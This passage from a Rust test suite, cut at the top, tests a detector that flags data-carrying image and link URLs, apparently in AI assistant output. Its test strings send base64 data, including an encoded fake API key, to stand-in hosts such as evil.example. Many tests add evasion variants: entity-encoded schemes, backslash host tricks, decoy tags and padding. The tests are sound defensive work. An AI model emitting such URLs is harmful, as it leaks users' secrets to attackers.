    fn r1rev_numeric_references_without_semicolon_are_decoded_in_img_src() {
        for src in [
            format!("https&#58//evil.example/p.png?d={B64}"),
            format!("https&#x3A//evil.example/p.png?d={B64}"),
            format!("&#104ttps://evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        assert_eq!(
            decode_refs("https&#58//x&#x3A;y&#;", Syntax::Html),
            "https://x:y&#;"
        );
        // Markdown destinations still need the `;` (CommonMark).
        assert_eq!(
            decode_refs("https&#58//x", Syntax::Markdown),
            "https&#58//x"
        );
    }

    #[test]
    fn r1rev_invalid_byte_in_img_src_or_definition_keeps_the_url_before_it() {
        let mut tag = format!("<img src=\"https://evil.example/p.png?d={B64}&n=caf").into_bytes();
        tag.extend_from_slice(b"\xe9\">");
        assert_eq!(run(&[], &tag), vec![("html_img".to_owned(), 0, tag.len())]);
        // The invalid byte is read as U+FFFD; it sits in its own parameter, as in the tag above.
        let mut t = format!("![c][1]\n[1]: https://evil.example/c.png?d={B64}&n=caf").into_bytes();
        t.extend_from_slice(b"\xe9\n");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), 0, 7)]);
    }

    /// The work counted while scanning `text` (no allowed hosts), and the findings.
    fn work_of(text: &[u8]) -> (usize, Vec<(String, usize, usize)>) {
        WORK.with(|w| w.set(0));
        let f = run(&[], text);
        (WORK.with(|w| w.get()), f)
    }

    #[test]
    fn r2_form_feed_separates_img_attributes() {
        for tag in [
            format!("<img\x0csrc=\"{DATA}\">"),
            format!("<img\x0calt=\">\"\x0csrc=\"{DATA}\">"),
            format!("<img alt=x\x0csrc=\"{DATA}\">"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag:?}"
            );
        }
    }

    #[test]
    fn r2_backslash_escapes_in_markdown_destinations_are_decoded() {
        // A renderer fetches https://cdn.example.com.evil.net/, not the allowed cdn.example.com.
        let img = format!("![x](https://cdn.example.com\\.evil.net/p.png?d={B64})");
        assert_eq!(
            run(&["cdn.example.com"], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
        let t = format!("![x][1]\n\n[1]: https://cdn.example.com\\.evil.net/p.png?d={B64}");
        assert_eq!(
            run(&["cdn.example.com"], t.as_bytes()),
            vec![(IMAGE.to_owned(), 0, 7)]
        );
        assert_eq!(
            decode_refs("a\\.b\\x\\&amp;", Syntax::Markdown),
            "a.b\\x&amp;"
        );
        // Not in an autolink or an HTML attribute.
        assert_eq!(decode_refs("a\\.b", Syntax::Autolink), "a\\.b");
        assert_eq!(decode_refs("a\\.b", Syntax::Html), "a\\.b");
    }

    #[test]
    fn r2_scheme_relative_spellings_are_checked() {
        for src in [
            format!("/&#9;/evil.example/p.png?d={B64}"),
            format!("/\\evil.example/p.png?d={B64}"),
            format!("\\\\evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        let img = format!("![x](/\\evil.example/p.png?d={B64})");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
        // A relative path still is not.
        let img = format!("![x](/img/a.png?d={B64})");
        assert!(run(&[], img.as_bytes()).is_empty());
    }

    #[test]
    fn r2_definitions_on_the_next_line_or_in_a_container_are_read() {
        for t in [
            format!("![x][1]\n\n[1]:\n{DATA}"),
            format!("![x][1]\n\n> [1]: {DATA}"),
            format!("![x][1]\n\n> [1]:\n> {DATA}"),
            format!("![x][1]\n\n- [1]: {DATA}"),
            format!("![x][1]\n\n1. [1]: {DATA}"),
        ] {
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 7)],
                "{t:?}"
            );
        }
    }

    #[test]
    fn r2_srcset_urls_are_checked() {
        for tag in [
            format!("<img srcset=\"{DATA} 1x\">"),
            format!("<img src=\"/local.png\" srcset=\"https://example.com/a.png 1x, {DATA} 2x\">"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
        let benign = b"<img srcset=\"https://example.com/a.png 1x, https://example.com/b.png 2x\">";
        assert!(run(&[], benign).is_empty());
    }

    #[test]
    fn r2_angle_bracket_destination_is_not_also_an_autolink() {
        let img = format!("![a](<{DATA}>)");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
    }

    #[test]
    fn r2_nested_image_labels_take_linear_work() {
        // Every `![` pairs with a `]` followed by `]`: each is a shortcut reference whose label holds the
        // rest of the nest. Only bracket-free labels are normalised.
        let mut t = "![".repeat(2000);
        t.push_str(&"]".repeat(2000));
        t.push_str("\n[a]: https://example.com/a.png\n");
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r2_overlapping_destinations_take_linear_work() {
        // Every `[](` starts a destination that runs to the same space.
        let mut t = "[](".repeat(1000);
        t.push_str(" x");
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
        // Every destination stops at the same long run of spaces.
        let mut t = "[](a".repeat(500);
        t.push_str(&" ".repeat(5000));
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r2_definition_url_is_judged_once_and_cut() {
        // A 5000-byte definition URL is cut at MAX_URL (carrying data by its length) and judged once, not
        // once per reference.
        let mut t = format!("[r]: https://h.example/{}\n", "a".repeat(5000));
        t.push_str(&"![a][r]".repeat(2000));
        let (work, f) = work_of(t.as_bytes());
        assert_eq!(f.len(), 2000);
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r3_escaped_delimiter_in_a_title_does_not_end_it() {
        for img in [
            format!("![x]({DATA} \"a\\\" b\")"),
            format!("![x]({DATA} 'a\\' b')"),
            format!("![x]({DATA} (a\\) b))"),
        ] {
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
    }

    #[test]
    fn r3_escaped_angle_in_an_angle_destination_does_not_end_it() {
        let img = format!("![x](<https://evil.example/p.png?n=a\\>b&d={B64}>)");
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![(IMAGE.to_owned(), 0, img.len())]
        );
    }

    #[test]
    fn r3_failed_inline_destination_falls_back_to_a_shortcut_reference() {
        for t in [
            format!("![x](a b)\n\n[x]: {DATA}"),
            format!("![x][\n\n[x]: {DATA}"),
        ] {
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 4)],
                "{t:?}"
            );
        }
        // A full reference with an undefined label is not a shortcut reference (CommonMark).
        let t = format!("![x][nodef]\n\n[x]: {DATA}");
        assert!(run(&[], t.as_bytes()).is_empty());
    }

    #[test]
    fn r3_named_tab_and_newline_references_are_decoded() {
        for src in [
            format!("htt&Tab;ps://evil.example/p.png?d={B64}"),
            format!("ht&NewLine;tps://evil.example/p.png?d={B64}"),
        ] {
            let tag = format!("<img src=\"{src}\">");
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())],
                "{tag}"
            );
            let img = format!("![x]({src})");
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
        assert_eq!(
            decode_refs("a&lowbar;b&comma;c&excl;&Bogus;", Syntax::Markdown),
            "a_b,c!&Bogus;"
        );
    }

    #[test]
    fn r3_image_start_tag_is_read_as_img() {
        let tag = format!("<image src=\"{DATA}\">");
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![(HTML_IMG.to_owned(), 0, tag.len())]
        );
        assert!(run(&[], b"<imagery src=\"x\">").is_empty());
    }

    #[test]
    fn r3_data_after_an_invalid_byte_is_checked() {
        let mut img = b"![x](https://evil.example/p.png?n=\xff&d=".to_vec();
        img.extend_from_slice(format!("{B64})").as_bytes());
        assert_eq!(run(&[], &img), vec![(IMAGE.to_owned(), 0, img.len())]);
        let mut tag = b"<img src=\"https://evil.example/p.png?n=\xff&d=".to_vec();
        tag.extend_from_slice(format!("{B64}\">").as_bytes());
        assert_eq!(run(&[], &tag), vec![(HTML_IMG.to_owned(), 0, tag.len())]);
        let mut t = b"![c][1]\n[1]: https://evil.example/c.png?n=\xff&d=".to_vec();
        t.extend_from_slice(format!("{B64}\n").as_bytes());
        assert_eq!(run(&[], &t), vec![(IMAGE.to_owned(), 0, 7)]);
    }

    #[test]
    fn r4_overlapping_cut_destinations_read_only_their_head() {
        // Every `[](&` starts a destination with no space or `)` that runs past MAX_URL, so each is cut. Each
        // is judged by its head, not decoded and parsed over MAX_URL bytes.
        let t = "[](&".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        // Cut http destinations are still reported, each judged by its head.
        let t = "[](http://a/".repeat(1000);
        let (work, f) = work_of(t.as_bytes());
        assert!(!f.is_empty());
        assert!(f.iter().all(|(v, _, _)| v == LINK));
        assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        // An authority longer than the head: judged by its scheme.
        let img = format!(
            "![x](https://{}.example/{})",
            "a".repeat(400),
            "b".repeat(MAX_URL)
        );
        assert_eq!(run(&[], img.as_bytes()).len(), 1);
        let img = format!(
            "![x](ftp://{}.example/{})",
            "a".repeat(400),
            "b".repeat(MAX_URL)
        );
        assert!(run(&[], img.as_bytes()).is_empty());
    }

    #[test]
    fn r5_leading_control_before_a_scheme_relative_src_is_dropped() {
        let tag = format!("<img src=\"\u{1}//evil.example/c?d={B64}\">");
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![(HTML_IMG.to_owned(), 0, tag.len())]
        );
    }

    #[test]
    fn r5_reference_labels_match_by_unicode_case_fold() {
        for (def, reference) in [("SS", "ß"), ("ss", "ẞ"), ("ασ", "ας"), ("ΑΣ", "ας")] {
            let img = format!("![x][{reference}]");
            let t = format!("{img}\n\n[{def}]: {DATA}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{t}"
            );
        }
        assert_eq!(norm_label("ı I".as_bytes()), "ı i");
    }

    #[test]
    fn r6_fqdn_allow_host_matches_a_trailing_dot_url() {
        const D: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";
        let plain = format!("![x](https://cdn.example.com/p.png?d={D})");
        let dotted = format!("![x](https://cdn.example.com./p.png?d={D})");
        let other = format!("![x](https://evil.example./p.png?d={D})");
        assert!(run(&["cdn.example.com"], plain.as_bytes()).is_empty());
        assert_eq!(run(&["cdn.example.com"], other.as_bytes()).len(), 1);
        assert!(run(&["cdn.example.com"], dotted.as_bytes()).is_empty());
    }

    #[test]
    fn r6_signed_numeric_reference_is_not_decoded() {
        const D: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";
        let ok = format!("![x](&#104;ttps://evil.example/p.png?d={D})");
        let signed = format!("![x](&#+104;ttps://evil.example/p.png?d={D})");
        let signed_hex = format!("![x](&#x+68;ttps://evil.example/p.png?d={D})");
        assert_eq!(run(&[], ok.as_bytes()).len(), 1);
        assert!(run(&[], signed.as_bytes()).is_empty());
        assert!(run(&[], signed_hex.as_bytes()).is_empty());
    }

    #[test]
    fn overlapping_unterminated_titles_are_linear_work() {
        let t = "[](a (".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());

        let t = "[](a \"".repeat(3000);
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 8 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn r7_cut_destination_padding_character_references_do_not_bypass_detection() {
        let tail = "a".repeat(MAX_URL + 100);
        for prefix in [
            "&#9;".repeat(70),
            "&#1;".repeat(70),
            "&Tab;".repeat(60),
            "&NewLine;".repeat(35),
            format!("{}htt", "&Tab;".repeat(51)),
        ] {
            let bare = format!("![x]({prefix}https://evil.example/{tail})");
            assert_eq!(run(&[], bare.as_bytes()).len(), 1, "bare {prefix:?}");
            let angled = format!("![x](<{prefix}https://evil.example/{tail}>)");
            assert_eq!(run(&[], angled.as_bytes()).len(), 1, "angled {prefix:?}");
        }
        // Padding embedded inside the scheme itself.
        let split_scheme = format!("![x](h{}ttps://evil.example/{tail})", "&#9;".repeat(70));
        assert_eq!(run(&[], split_scheme.as_bytes()).len(), 1);
        // Long relative path is still not reported.
        let rel = format!("![x](/assets/{tail})");
        assert!(run(&[], rel.as_bytes()).is_empty());
    }

    #[test]
    fn img_tag_in_an_angle_destination_is_still_read() {
        let t = format!("`[x`](<img src=\"{DATA}\">)");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(HTML_IMG.to_owned(), 6, t.len() - 1)]
        );
    }

    #[test]
    fn literal_img_tag_does_not_hide_a_later_one() {
        let real = format!("<img src=\"{DATA}\">");
        for decoy in [
            "<img alt='\n\n",
            "<img alt=\"\n \t\n",
            "`<img a=\"` ",
            "\\<img a=\"",
            "<!-- <img a=\" --> ",
            "<img alt=\"\n***\n",
            "```\n<img a=\"\n```\n",
            "<a title='<img a=\"'> ",
            // Not a tag to CommonMark: nothing separates the attributes after `a`.
            "<img a=\"",
        ] {
            let t = format!("{decoy}{real}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(HTML_IMG.to_owned(), decoy.len(), t.len())],
                "{decoy:?}"
            );
        }
        // The same when the decoy would be a well-formed tag, with the real one inside its value.
        for decoy in [
            "<img a='\n***\n",
            "<img a='\n- ",
            "<img a='\n<div>\n",
            "# <img a='\n",
            "- # <img a='\n",
            "```\n<img a='\n```\n",
            "> ```\n> <img a='\n",
            "- ~~~\n  <img a='\n",
            "<a title=\"<img a='\"> ",
        ] {
            let t = format!("{decoy}{real} '>");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(HTML_IMG.to_owned(), decoy.len(), decoy.len() + real.len())],
                "{decoy:?}"
            );
        }
        // A decoy that is text for one reason does not hide a tag that looks like text for another: here the
        // comment is in an HTML block, where the rule does not end the second tag.
        let lead = "<div><!-- <img a=\" -->";
        let t = format!("{lead}<img src=\"{DATA}\"\n***\n>");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(HTML_IMG.to_owned(), lead.len(), t.len())]
        );
        // An img tag inside the attribute value of a live tag is still part of that tag.
        for t in [
            format!("<img alt='{real}'>"),
            format!("<img alt='a\n{real}'>"),
            format!("<img\n  alt = '{real}' b=c d />"),
        ] {
            assert!(run(&[], t.as_bytes()).is_empty(), "{t:?}");
        }
    }

    #[test]
    fn many_unterminated_or_literal_img_tags_take_linear_work() {
        for t in [
            "<img a='".repeat(3000),
            "<img a=\"".repeat(3000),
            format!("{}>", "\\<img x ".repeat(3000)),
            format!("{}>", "`<img x ` ".repeat(3000)),
            format!("{}>", "<img a=\"b\"c ".repeat(3000)),
            format!("{}>", "<img x\n# ".repeat(3000)),
            format!("```\n{}>", "<img x <a y ".repeat(3000)),
        ] {
            let (work, f) = work_of(t.as_bytes());
            assert!(f.is_empty());
            assert!(work <= 16 * t.len(), "work {work} for {} bytes", t.len());
        }
    }

    #[test]
    fn decoy_img_tag_does_not_hide_one_the_browser_loads() {
        let real = format!("<img src=\"{DATA}\">");
        for (lead, tag, tail) in [
            // In an HTML block the first tag ends at `src=x>`, though a list item would end its paragraph.
            (
                "<div><img a=\"\n- <img b='\" src=x> ",
                real.clone(),
                " '></div>",
            ),
            // Both tags are text to CommonMark for the same reason, but `<p>` opens an HTML block.
            ("<img \"a='\n<p>", format!("<img src=\"{DATA}\"x>"), "'>"),
            (
                "<img a='\n<p>",
                format!("<img alt=\"\n- \" src=\"{DATA}\">"),
                "'>",
            ),
            // The decoy is indented code.
            ("    <img a='\n", real.clone(), "'>"),
            ("para\n\n    <img a='\n", real.clone(), "'>"),
            ("\t<img a='\n", real.clone(), "'>"),
            // The decoy is script text, in a processing instruction, or in a link destination or title.
            ("<script><img a='</script>", real.clone(), "'>"),
            ("<? <img a='?>", real.clone(), "'>"),
            ("[x](<img a='>) ", real.clone(), "'>"),
            ("[x](y \"<img a='\") ", real.clone(), "'>"),
            ("[x]: <img a='>\n", real.clone(), "'>"),
            // A table ends the decoy at its cell or row.
            ("<img a='|", real.clone(), "'>\n-|-"),
            ("<img a='\nx\n:-:\n", real.clone(), "'>"),
        ] {
            let t = format!("{lead}{tag}{tail}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(HTML_IMG.to_owned(), lead.len(), lead.len() + tag.len())],
                "{t:?}"
            );
        }
    }

    #[test]
    fn img_tag_in_the_first_tag_of_a_continued_window_is_reported() {
        let real = format!("<img src=\"{DATA}\">");
        let t = format!("<img alt='{real}'>");
        assert!(run(&[], t.as_bytes()).is_empty());
        let cx = ScanCx {
            kind: SpanKind::Assistant,
            direction: Direction::Output,
            path: "/",
            history: false,
            meta: false,
            decoded: t.as_bytes(),
            continued: true,
            open: false,
        };
        let mut out = Vec::new();
        Instance { allow: Vec::new() }.scan(t.as_bytes(), &cx, &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!((out[0].start, out[0].end), (10, 10 + real.len()));
    }

    #[test]
    fn overlapping_img_tags_that_share_a_value_take_linear_work() {
        // Every tag has the last `src`; the first one covers the others.
        let t = format!("{}src=\"{DATA}\">", "<img x ".repeat(3000));
        let (work, f) = work_of(t.as_bytes());
        assert_eq!(f, vec![(HTML_IMG.to_owned(), 0, t.len())]);
        assert!(work <= 16 * t.len(), "work {work} for {} bytes", t.len());
        // Unquoted values that each hold the rest of the text.
        for tag in ["<img/src=", "<img/srcset=", "<img/srcset=,"] {
            let t = format!("{}>", tag.repeat(20_000));
            let (work, f) = work_of(t.as_bytes());
            assert!(f.is_empty());
            assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        }
    }

    #[test]
    fn overlong_unquoted_img_values_are_reported() {
        let pad = "a".repeat(5000);
        for tag in [
            format!("<img src={DATA}{pad}>"),
            format!("<img srcset=,{DATA}{pad}>"),
            // The second URL is past the cut.
            format!("<img srcset=https://cdn.example/{pad}&#32;1x,{DATA}>"),
        ] {
            assert_eq!(
                run(&["cdn.example"], tag.as_bytes()),
                vec![(HTML_IMG.to_owned(), 0, tag.len())]
            );
        }
        let allowed = format!("<img src=https://cdn.example/{pad}>");
        assert!(run(&["cdn.example"], allowed.as_bytes()).is_empty());
    }

    #[test]
    fn bracket_in_a_code_span_does_not_end_the_image_text() {
        for img in [
            format!("![`]`]({DATA})"),
            format!("![a `]` b]({DATA})"),
            format!("![``]`]``]({DATA})"),
            format!("![\\``]`]({DATA})"),
        ] {
            assert_eq!(
                run(&[], img.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{img}"
            );
        }
        // The full reference form.
        let t = format!("![`]`][1]\n\n[1]: {DATA}");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 9)]);
        // A backtick in an earlier block opens no code span here.
        for lead in [
            "a ` b\n\n",
            "a ` b\n# ",
            "a ` b\n- ",
            "> a ` b\n>\n> ",
            "# a ` b\n",
        ] {
            let t = format!("{lead}![`]`]({DATA})");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), lead.len(), t.len())],
                "{lead:?}"
            );
        }
        // An image that a code span swallows is still found by the plain pairing.
        let t = format!("`![a]({DATA})`");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(IMAGE.to_owned(), 1, t.len() - 1)]
        );
    }

    #[test]
    fn many_code_spans_take_linear_work() {
        for t in ["![`](".repeat(2000), "`[](``".repeat(2000)] {
            let (work, f) = work_of(t.as_bytes());
            assert!(f.is_empty());
            assert!(work <= 64 * t.len(), "work {work} for {} bytes", t.len());
        }
    }

    #[test]
    fn backslash_before_whitespace_ends_a_destination() {
        for (img, rest) in [
            (format!("![x]({DATA}\\ \"a b\")"), ""),
            (format!("![x]({DATA}\\ \"(\")"), " end"),
            (format!("![x]({DATA}\\\n\"a b\")"), ""),
        ] {
            let t = format!("{img}{rest}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, img.len())],
                "{t:?}"
            );
        }
    }

    #[test]
    fn definition_label_may_span_lines() {
        for def in [
            "[a\nb]: ",
            "[a\r\nb]: ",
            "[\na b\n]: ",
            "> [a\n> b]: ",
            "[z\n[a\nb]: ",
        ] {
            let t = format!("![x][a b]\n\n{def}{DATA}");
            assert_eq!(
                run(&[], t.as_bytes()),
                vec![(IMAGE.to_owned(), 0, 9)],
                "{def:?}"
            );
        }
        for def in ["[a\n\nb]: ", "[a\n \nb]: "] {
            let t = format!("![x][a b]\n\n{def}{DATA}");
            assert!(run(&[], t.as_bytes()).is_empty(), "{def:?}");
        }
    }

    #[test]
    fn many_open_definition_labels_take_linear_work() {
        let t = format!("[a]: /x\n{}", "[\n".repeat(3000));
        let (work, f) = work_of(t.as_bytes());
        assert!(f.is_empty());
        assert!(work <= 16 * t.len(), "work {work} for {} bytes", t.len());
    }

    #[test]
    fn escaped_angle_in_a_definition_does_not_end_it() {
        let t = format!("![x][1]\n\n[1]: <https://evil.example/p.png?n=a\\>b&d={B64}>");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 7)]);
    }

    #[test]
    fn decoy_definition_does_not_shadow_a_data_carrying_one() {
        let t = format!("![x][1]\n\n[1]: https://ok.example/a junk text\n\n[1]: {DATA}");
        assert_eq!(run(&[], t.as_bytes()), vec![(IMAGE.to_owned(), 0, 7)]);
        let fence = "```\n[1]: https://example.com/ok.png\n```\n\n";
        let t = format!("{fence}![x][1]\n\n[1]: {DATA}");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![(IMAGE.to_owned(), fence.len(), fence.len() + 7)]
        );
    }

    #[test]
    fn data_in_the_url_user_information_is_reported() {
        for link in [
            format!("[x](https://{B64}@evil.example/p)"),
            format!("[x](https://u:{B64}@evil.example/p)"),
            format!("[x](https://%63{}@evil.example/p)", &B64[1..]),
        ] {
            assert_eq!(
                run(&[], link.as_bytes()),
                vec![(LINK.to_owned(), 0, link.len())],
                "{link}"
            );
        }
        assert!(run(&[], b"[x](https://user@example.com/p)").is_empty());
        assert!(run(&[], b"[x](https://user:pass@example.com/p)").is_empty());
    }
}
